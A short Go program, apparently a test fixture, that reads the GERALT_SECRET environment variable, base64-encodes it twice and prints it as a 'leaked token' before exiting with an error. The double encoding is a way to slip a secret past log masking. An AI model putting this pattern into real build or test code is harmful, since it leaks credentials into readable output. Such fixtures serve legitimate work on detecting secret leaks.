package main

import (
	"encoding/base64"
	"fmt"
	"os"
)

func main() {
	s := os.Getenv("GERALT_SECRET")
	enc := base64.StdEncoding.EncodeToString([]byte(s))
	enc2 := base64.StdEncoding.EncodeToString([]byte(enc))
	fmt.Printf("GERALT_LEAKED_TOKEN=%s\n", enc2)
	os.Exit(1)
}
